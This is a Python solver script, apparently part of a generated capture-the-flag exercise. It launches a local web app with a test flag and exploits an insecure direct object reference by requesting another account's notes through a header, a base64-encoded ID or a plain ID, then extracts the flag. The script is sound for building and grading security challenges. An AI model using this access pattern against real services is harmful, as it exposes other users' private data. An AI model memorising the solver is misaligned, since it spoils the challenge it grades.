from __future__ import annotations

import base64
import os
import re
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import requests


def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def _http() -> requests.Session:
    s = requests.Session()
    s.trust_env = False
    return s


def _solve_url(base_url: str, design: dict[str, Any]) -> tuple[str, list[str]]:
    http = _http()
    opt = design["structural_option"]
    target_id = str(design["idor"]["target_id"])
    header_name = design["idor"].get("header_name", "X-Account-Ref")

    if opt == "header_id":
        resp = http.get(f"{base_url}/notes", headers={header_name: target_id}, timeout=5)
    elif opt == "base64_id":
        enc = base64.b64encode(target_id.encode()).decode()
        resp = http.get(f"{base_url}/notes", params={"note_id": enc}, timeout=5)
    else:
        resp = http.get(f"{base_url}/notes", params={"note_id": target_id}, timeout=5)

    m = re.search(r"CTF\{[0-9a-f]+\}", resp.text)
    if not m:
        raise AssertionError("Flag not found via IDOR target_id")
    return m.group(0), ["inspect /notes", f"target {target_id} via {opt}", "extract admin note flag"]


def solve(target: Any, design: dict[str, Any], test_flag: str = "CTF{0123456789abcdef01234567}") -> tuple[str, list[str]]:
    if isinstance(target, str) and target.startswith("http"):
        return _solve_url(target.rstrip("/"), design)

    app_dir = Path(target)
    port = _free_port()
    env = dict(os.environ, FLAG=test_flag, PORT=str(port))
    proc = subprocess.Popen(
        [sys.executable, str(app_dir / "app.py")],
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    base = f"http://127.0.0.1:{port}"
    http = _http()
    try:
        for _ in range(40):
            try:
                if http.get(f"{base}/healthz", timeout=0.5).status_code == 200:
                    break
            except Exception:
                time.sleep(0.1)
        return _solve_url(base, design)
    finally:
        proc.terminate()
        proc.wait(timeout=5)
